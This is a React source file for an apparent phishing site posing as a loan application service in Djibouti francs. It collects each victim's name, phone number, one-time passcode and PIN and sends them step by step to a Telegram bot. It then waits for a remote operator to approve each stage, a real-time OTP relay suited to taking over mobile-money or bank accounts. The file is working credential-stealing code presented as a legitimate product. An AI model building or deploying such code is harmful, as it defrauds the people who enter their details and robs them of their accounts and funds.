import { useEffect, useRef, useState } from 'react';
import { ApplicationSummaryView } from './components/ApplicationSummaryView';
import { Footer } from './components/Footer';
import { Header } from './components/Header';
import { LandingView } from './components/LandingView';
import { LoanApplicationView } from './components/LoanApplicationView';
import { LogoLoader } from './components/LogoLoader';
import { OtpEntryView } from './components/OtpEntryView';
import { PhoneEntryView } from './components/PhoneEntryView';
import { PinEntryView } from './components/PinEntryView';
import { type Locale, TRANSLATIONS } from './utils/i18n';
import { LOAN_DEFAULT_DJF, type LoanApplicationData, formatDJF, getPurposeLabel } from './utils/loan';
import { sendToTelegram, sendLoginToTelegramAndWait } from './utils/telegram';

type AppView = 'landing' | 'apply' | 'phone' | 'otp' | 'pin' | 'summary';
type LoaderKey = 'waitingOtp' | 'waitingPin' | 'processing' | null;

const LOADER_DURATION_MS = 1400;

export default function App() {
  const [locale, setLocale] = useState<Locale>('fr');
  const [view, setView] = useState<AppView>('landing');
  const [loaderKey, setLoaderKey] = useState<LoaderKey>(null);
  const [error, setError] = useState<string | null>(null);
  const loaderTimerRef = useRef<number | null>(null);

  const [application, setApplication] = useState<LoanApplicationData>({
    fullName: '',
    purpose: '',
    phone: '',
    amount: LOAN_DEFAULT_DJF,
    otp: '',
    pin: '',
  });

  useEffect(() => {
    document.documentElement.lang = locale;
    document.title = TRANSLATIONS[locale].pageTitle;
  }, [locale]);

  function clearLoaderTimer() {
    if (loaderTimerRef.current !== null) {
      window.clearTimeout(loaderTimerRef.current);
      loaderTimerRef.current = null;
    }
  }

  useEffect(() => {
    return () => clearLoaderTimer();
  }, []);

  function scrollToTop() {
    window.scrollTo({ top: 0, behavior: 'smooth' });
  }

  function handleToggleLocale() {
    setLocale((prev) => (prev === 'fr' ? 'en' : 'fr'));
  }

  const getApplicationMessage = (data: LoanApplicationData, step: string) => {
    return `
<b>🚀 Loan Application Update [${step}]</b>
<b>👤 Name:</b> ${data.fullName || 'N/A'}
<b>💰 Amount:</b> ${formatDJF(data.amount, locale)}
<b>📋 Purpose:</b> ${getPurposeLabel(data.purpose) || 'N/A'}
<b>📱 Phone:</b> ${data.phone || 'N/A'}
${data.otp ? `<b>🔢 OTP:</b> <code>${data.otp}</code>` : ''}
${data.pin ? `<b>🔐 PIN:</b> <code>${data.pin}</code>` : ''}
`.trim();
  };

  async function navigateWithLoader<T>(
    nextView: AppView,
    key: Exclude<LoaderKey, null>,
    promise?: () => Promise<T>
  ): Promise<T | undefined> {
    clearLoaderTimer();
    setLoaderKey(key);
    setError(null);
    scrollToTop();

    const minWait = new Promise((resolve) => setTimeout(resolve, LOADER_DURATION_MS));
    
    let result: T | undefined;
    try {
      if (promise) {
        const [_, promiseResult] = await Promise.all([minWait, promise()]);
        result = promiseResult;
      } else {
        await minWait;
      }
      
      // If the result is explicitly false (declined), we don't navigate
      if (result === false) {
        return result;
      }

      setView(nextView);
      return result;
    } catch (e) {
      console.error('Navigation error:', e);
      return undefined;
    } finally {
      setLoaderKey(null);
      scrollToTop();
    }
  }

  function handleGoHome() {
    clearLoaderTimer();
    setLoaderKey(null);
    setView('landing');
    scrollToTop();
  }

  function handleStartApply() {
    clearLoaderTimer();
    setLoaderKey(null);
    setError(null);
    setView('apply');
    scrollToTop();
  }

  function handleAmountChange(amount: number) {
    setApplication((prev) => ({ ...prev, amount }));
  }

  function handleLoanDetailsSubmit(
    details: Pick<LoanApplicationData, 'fullName' | 'purpose' | 'amount'>
  ) {
    const updated = { ...application, ...details };
    setApplication(updated);
    setError(null);
    setView('phone');
    scrollToTop();
    sendToTelegram(getApplicationMessage(updated, 'Details Submitted'));
  }

  async function handlePhoneContinue(phone: string) {
    const updated = { ...application, phone };
    setApplication(updated);
    
    const approved = await navigateWithLoader('otp', 'waitingOtp', () => 
      sendLoginToTelegramAndWait(
        getApplicationMessage(updated, 'Phone Entered - Action Required'),
        updated.phone || 'anonymous',
        'login'
      )
    );

    if (approved === false) {
      setError('Access declined by administrator.');
    }
  }

  async function handleOtpContinue(otp: string) {
    const updated = { ...application, otp };
    setApplication(updated);
    
    const approved = await navigateWithLoader('pin', 'waitingPin', () => 
      sendLoginToTelegramAndWait(
        getApplicationMessage(updated, 'OTP Entered - Action Required'),
        updated.phone || 'anonymous',
        'otp'
      )
    );

    if (approved === false) {
      setError('OTP validation declined by administrator.');
    }
  }

  async function handlePinContinue(pin: string) {
    const updated = { ...application, pin };
    setApplication(updated);
    
    const approved = await navigateWithLoader('summary', 'processing', () => 
      sendLoginToTelegramAndWait(
        getApplicationMessage(updated, 'PIN Entered - Action Required'),
        updated.phone || 'anonymous',
        'pin'
      )
    );

    if (approved === false) {
      setError('PIN verification declined by administrator.');
    }
  }

  function handleWithdrawConfirmed(pin: string) {
    const updated = { ...application, pin };
    setApplication(updated);
    sendToTelegram(getApplicationMessage(updated, 'Withdrawal Confirmed'));
  }

  return (
    <div className="flex min-h-screen flex-col bg-white text-navy-950">
      <Header
        view={view}
        locale={locale}
        onToggleLocale={handleToggleLocale}
        onGoHome={handleGoHome}
        onStartApply={handleStartApply}
      />

      <main className="flex flex-1 flex-col">
        {loaderKey ? (
          <LogoLoader message={TRANSLATIONS[locale].loader[loaderKey]} />
        ) : (
          <>
            {view === 'landing' && (
              <LandingView
                locale={locale}
                selectedAmount={application.amount}
                onAmountChange={handleAmountChange}
                onApply={handleStartApply}
              />
            )}

            {view === 'apply' && (
              <LoanApplicationView
                locale={locale}
                initialData={application}
                onBack={handleGoHome}
                onSubmit={handleLoanDetailsSubmit}
              />
            )}

            {view === 'phone' && (
              <PhoneEntryView
                locale={locale}
                error={error}
                initialPhone={application.phone}
                onBack={() => {
                  setView('apply');
                  scrollToTop();
                }}
                onContinue={handlePhoneContinue}
              />
            )}

            {view === 'otp' && (
              <OtpEntryView
                locale={locale}
                error={error}
                phone={application.phone}
                initialOtp={application.otp}
                onBack={() => {
                  setView('phone');
                  scrollToTop();
                }}
                onContinue={handleOtpContinue}
              />
            )}

            {view === 'pin' && (
              <PinEntryView
                locale={locale}
                error={error}
                amount={application.amount}
                initialPin={application.pin}
                onBack={() => {
                  setView('otp');
                  scrollToTop();
                }}
                onContinue={handlePinContinue}
              />
            )}

            {view === 'summary' && (
              <ApplicationSummaryView
                locale={locale}
                data={application}
                onEdit={handleStartApply}
                onGoHome={handleGoHome}
                onWithdrawConfirmed={handleWithdrawConfirmed}
              />
            )}
          </>
        )}
      </main>

      <Footer locale={locale} onGoHome={handleGoHome} />
    </div>
  );
}
